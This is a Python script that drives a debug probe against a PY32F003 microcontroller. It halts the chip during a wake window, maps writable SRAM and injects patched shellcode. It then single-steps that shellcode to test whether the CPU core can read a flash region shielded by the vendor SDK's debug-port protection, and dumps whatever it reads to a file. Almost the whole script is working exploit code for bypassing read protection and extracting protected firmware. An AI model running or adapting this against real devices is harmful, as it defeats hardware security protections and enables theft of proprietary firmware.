#!/usr/bin/env python3
"""One-shot: catch the wake window, map writable SRAM, place the shellcode in a
VERIFIED-writable spot above SP, run it, and report whether the core can read
the SDK-protected region."""
import sys, time, io, contextlib, hashlib
sys.path.insert(0,'/Users/name/blackmagic/py32-board-tools')
from pyrsp_py32f003 import PY32F003
DEV='/dev/cu.usbmodem1101'
MAGIC=0x5DA55DA5
SRC=0x08000000; LEN=0x40

def q(d, fn, *a):
    with contextlib.redirect_stdout(io.StringIO()):
        return fn(*a)

def main():
    sc=open('/tmp/sdkread.bin','rb').read()
    d=None; t0=time.time()
    while time.time()-t0 < 900:
        try:
            with contextlib.redirect_stdout(io.StringIO()):
                d=PY32F003(device=DEV,verbose=False); d.halt()
            break
        except Exception: time.sleep(0.2)
    if d is None: print("no wake window in 900s"); return 1
    print("CAUGHT window")
    sp=q(d,d.read_register,'sp'); pc=q(d,d.read_pc)
    print("PC=0x%08x SP=0x%08x"%(pc,sp))

    # 1) map writable SRAM
    # find top of writable SRAM at 0x100 granularity, then refine to 0x10
    top=None
    for a in range(0x20000000,0x20002001,0x100):
        try:
            orig=q(d,d.read_u32,a)
            q(d,d.write_u32,a,0xDEADBEEF); rb=q(d,d.read_u32,a)
            q(d,d.write_u32,a,orig)
            if rb==0xDEADBEEF: top=a
            elif top is not None: break
        except Exception:
            if top is not None: break
    end=top+0x100
    for a in range(top, top+0x100, 0x10):
        try:
            orig=q(d,d.read_u32,a)
            q(d,d.write_u32,a,0xDEADBEEF); rb=q(d,d.read_u32,a)
            q(d,d.write_u32,a,orig)
            if rb!=0xDEADBEEF: end=a; break
        except Exception: end=a; break
    print("writable SRAM ends at 0x%08x (SP=0x%08x, gap=%d bytes)"%(end,sp,end-sp))
    # lay out downward from the top of RAM, keeping clear of SP
    base=(sp+0x20+0xF)&~0xF          # leave a little stack headroom
    SC_ADDR=base
    CFG=SC_ADDR+0x30
    DEST=CFG+0x20
    avail=end-DEST
    if avail < 16:
        print("no room: SC=0x%08x CFG=0x%08x DEST=0x%08x end=0x%08x"%(SC_ADDR,CFG,DEST,end)); return 1
    global LEN
    LEN=min(LEN, avail & ~3)
    print("chose SC=0x%08x CFG=0x%08x DEST=0x%08x LEN=%d"%(SC_ADDR,CFG,DEST,LEN))

    # 2) baseline: debugger view
    dbg=bytes(q(d,d.dump_memory,SRC,64))
    print("debugger sees: %s (%d/64 zero)"%(' '.join('%02x'%b for b in dbg[:16]),sum(1 for b in dbg if b==0)))

    # 3) place shellcode with the CFG address patched in
    scb=bytearray(sc)
    # literal pool word at end holds CFG base (0x20000c00) -> patch it
    old=(0x20000C00).to_bytes(4,'little')
    i=scb.find(old)
    if i<0: print("could not find CFG literal in shellcode"); return 1
    scb[i:i+4]=CFG.to_bytes(4,'little')
    for j in range(0,len(scb),4):
        q(d,d.write_u32,SC_ADDR+j,int.from_bytes(scb[j:j+4].ljust(4,b'\0'),'little'))
    back=bytes(q(d,d.dump_memory,SC_ADDR,len(scb)))
    if back!=bytes(scb):
        print("SHELLCODE VERIFY FAILED"); 
        print("  want:",' '.join('%02x'%b for b in scb))
        print("  got :",' '.join('%02x'%b for b in back))
        return 1
    print("shellcode verified (%d bytes, CFG literal patched)"%len(scb))

    # 4) config + poison dest
    q(d,d.write_u32,CFG+0x00,MAGIC)
    q(d,d.write_u32,CFG+0x04,SRC)
    q(d,d.write_u32,CFG+0x08,LEN)
    q(d,d.write_u32,CFG+0x0C,DEST)
    q(d,d.write_u32,CFG+0x10,0)
    for j in range(0,LEN,4): q(d,d.write_u32,DEST+j,0xA5A5A5A5)

    # 5) run
    # refresh regs first: set_reg writes ALL regs from cache via the G packet,
    # so a stale cache would clobber SP/LR.
    # mask ALL interrupts (PRIMASK=1) so nothing vectors into firmware mid-run,
    # and point SP at a safe spot so any push doesn't wander.
    q(d, d.rsp.refresh_regs)
    try:
        q(d, d.rsp.set_reg, 'primask', 1)
    except Exception: pass
    q(d, d.rsp.refresh_regs)
    q(d, d.rsp.set_reg, 'pc', SC_ADDR & ~1)
    q(d, d.rsp.refresh_regs)
    pc_check = int(d.rsp.regs['pc'],16)
    print("PC set to 0x%08x (want 0x%08x)"%(pc_check, SC_ADDR & ~1))
    steps=0
    for _ in range(LEN*10+400):
        try: q(d, d.rsp.step)
        except Exception as e:
            print("step failed after %d: %s"%(steps,str(e)[:60])); break
        steps+=1
        if steps % 32 == 0:
            cur=int(d.rsp.regs['pc'],16)
            if not (SC_ADDR-4 <= cur <= SC_ADDR+len(scb)+4):
                print("  left shellcode at step %d -> PC=0x%08x"%(steps,cur)); break
            if q(d,d.read_u32,CFG+0x10)==2: break
    print("stepped %d instructions"%steps)
    st=q(d,d.read_u32,CFG+0x10); npc=q(d,d.read_pc)
    out=bytes(q(d,d.dump_memory,DEST,LEN))
    print("status=%d PC_after=0x%08x"%(st,npc))
    print("core read: %s"%' '.join('%02x'%b for b in out[:16]))
    z=sum(1 for b in out if b==0); p=sum(1 for b in out if b==0xA5)
    print("  zeros=%d poison=%d other=%d of %d"%(z,p,LEN-z-p,LEN))
    if p==LEN: print("=> shellcode did NOT run")
    elif z==LEN: print("=> CORE IS ALSO BLOCKED (reads zeros too)")
    else:
        print("=> *** CORE CAN READ IT *** protection is debug-port-only")
        open('/tmp/sdk_region.bin','wb').write(out)
        print("   saved /tmp/sdk_region.bin md5=%s"%hashlib.md5(out).hexdigest())
    return 0
sys.exit(main())
